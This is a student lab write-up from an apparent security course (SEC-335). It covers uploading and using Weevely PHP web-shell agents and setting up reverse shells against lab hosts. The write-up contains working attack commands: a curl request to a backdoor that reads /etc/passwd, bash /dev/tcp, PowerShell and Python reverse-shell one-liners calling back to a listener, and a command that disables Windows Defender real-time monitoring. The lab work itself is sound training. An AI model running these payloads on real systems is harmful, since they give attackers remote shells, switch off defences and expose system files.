# Lab 8.1 - Weevely

## Provide a screenshot that shows the relevant tcp stream similar to the one below.  Create a capture filter on port 80 when you do so

Use the same backdoor we set up during week 7
```
curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/etc/passwd
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/ed59d619-e712-4132-83c9-b99621af3991)

## Investigate weevely (a tool in kali). Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session.

Use the same method to upload the php agent as the backdoor in week 7

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/aa33d450-fb52-46a9-a86c-14550cf8bc43)

```
weevely http://10.0.5.25/upload/deane_weevly.php passwd1234
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c7c6bb6d-a88e-4a6b-9103-34bed5267167)

## Provide a screenshot similar to the one below that displays the encoded tcp stream from a weevely dump of /etc/passwd. Make sure to use a capture filter of port 80, to limit traffic.

Using the capture filter for `tcp port 80` and then filter by `tcp.stream eq 1` and run `cat /etc/passwd` on weevely agent


![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c323e149-840a-4ac0-9c82-a4231f8511f5)


# Lab 8.2 - Reverse Shells

Created a listener on tcp port 4449 on my kali box
```
nc -nlvp 4449
```
Template: `nc [IP address of listener] 4449`

`nc`: This is the Netcat command, a versatile networking tool used for reading from and writing to network connections using TCP or UDP.

> `-n`: This option tells Netcat not to do any DNS resolution. It ensures that Netcat doesn't try to resolve names, which can speed up operations and is useful when working with IP addresses directly.

> `-l`: This puts Netcat into listening mode, where it waits for incoming connections.

> `-v`: Verbose mode. Netcat will provide more detailed information about the connection and any data that is received.

`-p 4449`: This specifies the port number on which Netcat will listen. In this case, it's port 4449.


Once I signed into rocky I used the native bash reverse shell to connect to the listener on my kali box
```
/bin/bash -i >& /dev/tcp/10.0.17.86/4449 0>&1
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/81ba3ef5-036f-4bf6-ba0c-9d3b769df5ea)

Do the same steps above but on weevely to access pippin this tinme, nothing changes

```
weevely http://10.0.5.25/upload/deane_weevly.php passwd1234
```
```
sudo nc -lvnp 4449
```
```
/bin/bash -i >& /dev/tcp/10.0.17.86/4449 0>&1
```

To run the reverse shell on my Windows box I ran the follow commands
```
sudo nc -lvnp 4449
```

(Need ADM Priv)

```
Set-MpPreference -DisableRealtimeMonitoring $true
```
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.86',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/42156840-e65c-40e1-8d78-57fa66edefa8)

Creating a python3 reverse shell on any of the linux targets

After some research I found a script on [this](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md#reverse-shell) github

```
sudo nc -lvnp 4449
```
```
python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('10.0.17.86',4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"
```
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/7350b1fe-4c25-421d-b5d1-1bcda189367c)


